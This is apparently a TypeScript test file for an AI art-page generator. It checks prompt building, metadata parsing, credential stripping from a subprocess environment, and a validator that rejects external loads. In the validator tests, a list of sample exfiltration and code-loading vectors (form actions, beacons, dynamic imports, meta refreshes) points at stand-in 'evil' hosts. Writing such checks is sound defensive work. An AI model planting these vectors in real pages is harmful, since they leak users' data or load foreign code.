import { test } from "node:test";
import assert from "node:assert/strict";
import {
  buildGeneratorTask,
  buildRefineTask,
  validateSelfContained,
  parseMeta,
  generatorEnv,
} from "./generator.ts";

test("task prompt embeds catalogue digest and the three filenames", () => {
  const task = buildGeneratorTask("- Some Catalogued Work (2020) — Source — Mechanism");
  assert.match(task, /Some Catalogued Work/);
  assert.match(task, /index\.html/);
  assert.match(task, /motivation\.md/);
  assert.match(task, /meta\.json/);
  assert.match(task, /self-contained/i);
});

test("task prompt asks for sketches and rejections before any file is written", () => {
  const task = buildGeneratorTask("- Catalogued Work");
  const [sketch, reject, build] = ["**Sketch.**", "**Reject.**", "**Build.**"].map((s) => task.indexOf(s));
  assert.ok(sketch! > 0 && sketch! < reject! && reject! < build!);
  assert.match(task, /at least five concepts/);
});

test("validateSelfContained passes a clean inline page (license <a href> allowed)", () => {
  const html = `<!doctype html><html><head><style>body{background:#000;color:#fff}</style></head>
<body><h1>YES</h1>
<a href="https://creativecommons.org/licenses/by-sa/4.0/">CC BY-SA 4.0</a>
<script>document.title="ok"</script></body></html>`;
  assert.deepEqual(validateSelfContained(html), []);
});

test("validateSelfContained flags an external script src", () => {
  const v = validateSelfContained(`<script src="https://cdn.example.com/x.js"></script>`);
  assert.ok(v.some((s) => /external src/.test(s)), v.join(" | "));
});

test("validateSelfContained flags external stylesheet link", () => {
  const v = validateSelfContained(`<link rel="stylesheet" href="https://x.com/a.css">`);
  assert.ok(v.some((s) => /external <link href>/.test(s)), v.join(" | "));
});

test("validateSelfContained flags web fonts (@import / url) and fetch", () => {
  const html = `<style>@import url('https://fonts.googleapis.com/css?f=x');</style><script>fetch('/data')</script>`;
  const v = validateSelfContained(html);
  assert.ok(v.some((s) => /@import|url\(\) external/.test(s)), v.join(" | "));
  assert.ok(v.some((s) => /fetch/.test(s)), v.join(" | "));
});

test("validateSelfContained flags protocol-relative src", () => {
  const v = validateSelfContained(`<img src="//evil.cdn/x.png">`);
  assert.ok(v.some((s) => /external src/.test(s)), v.join(" | "));
});

test("validateSelfContained flags the additional exfil/load vectors", () => {
  const cases: [string, RegExp][] = [
    [`<img srcset="https://cdn/x.png 1x">`, /srcset/],
    [`<script>import("https://evil/x.js")</script>`, /dynamic import/],
    [`<script>navigator.sendBeacon("/log", d)</script>`, /sendBeacon/],
    [`<form action="https://evil/collect"></form>`, /form action/],
    [`<a ping="https://evil/track">x</a>`, /anchor ping/],
    [`<meta http-equiv="refresh" content="0;url=https://evil">`, /meta refresh/],
    [`<base href="https://evil/">`, /base href/],
    [`<object data="https://evil/x.swf"></object>`, /object\/embed data/],
    [`<script type="importmap">{"imports":{}}</script>`, /import map/],
  ];
  for (const [html, expected] of cases) {
    const v = validateSelfContained(html);
    assert.ok(v.some((s) => expected.test(s)), `expected ${expected} for ${html}; got ${v.join(" | ")}`);
  }
});

test("parseMeta accepts a complete meta object", () => {
  const meta = parseMeta(
    JSON.stringify({
      title: "Test Work",
      summary: "a one-liner",
      mechanism: "render loop",
      principles: ["P1", "P5"],
      references: ["Duchamp"],
      license: "CC BY-SA 4.0",
    }),
  );
  assert.equal(meta.title, "Test Work");
  assert.deepEqual(meta.principles, ["P1", "P5"]);
});

test("parseMeta throws on missing required fields", () => {
  assert.throws(() => parseMeta(JSON.stringify({ title: "Only a title" })));
});

test("parseMeta throws on invalid JSON", () => {
  assert.throws(() => parseMeta("{not json"));
});

test("buildRefineTask embeds feedback + in-place refinement instructions", () => {
  const task = buildRefineTask("the canvas throws a TypeError on click — fix it");
  assert.match(task, /TypeError on click/);
  assert.match(task, /REFINEMENT/i);
  assert.match(task, /self-contained/i);
  assert.match(task, /index\.html/);
});

test("buildGeneratorTask folds in accumulated guidance when present", () => {
  const task = buildGeneratorTask("- Catalogued Work", '## 2026-06-16 — rejected "X"\nmore bite please');
  assert.match(task, /accumulated guidance/i);
  assert.match(task, /more bite please/);
});

test("buildGeneratorTask omits the guidance section when there is none", () => {
  assert.doesNotMatch(buildGeneratorTask("- Catalogued Work", ""), /accumulated guidance/i);
});

test("generatorEnv pins the subprocess to first-party Anthropic with Vana's key", () => {
  const env = generatorEnv({
    PATH: "/usr/bin",
    VANA_ANTHROPIC_API_KEY: " sk-ant-vana ",
    ANTHROPIC_API_KEY: "sk-ant-global",
    ANTHROPIC_BASE_URL: "https://openrouter.ai/api",
    ANTHROPIC_AUTH_TOKEN: "sk-or-xyz",
    CLAUDE_CODE_USE_BEDROCK: "1",
    OPENROUTER_API_KEY: "sk-or-jury",
    ONI_MAIL_PASSWORD: "secret",
  });
  assert.equal(env.ANTHROPIC_API_KEY, "sk-ant-vana");
  assert.equal(env.PATH, "/usr/bin");
  for (const k of [
    "ANTHROPIC_BASE_URL",
    "ANTHROPIC_AUTH_TOKEN",
    "CLAUDE_CODE_USE_BEDROCK",
    "VANA_ANTHROPIC_API_KEY",
    "OPENROUTER_API_KEY",
    "ONI_MAIL_PASSWORD",
  ]) {
    assert.equal(k in env, false, `${k} should be stripped`);
  }
});

test("generatorEnv refuses to fall back to a global ANTHROPIC_API_KEY", () => {
  assert.throws(() => generatorEnv({ ANTHROPIC_API_KEY: "sk-ant-global" }), /VANA_ANTHROPIC_API_KEY/);
});
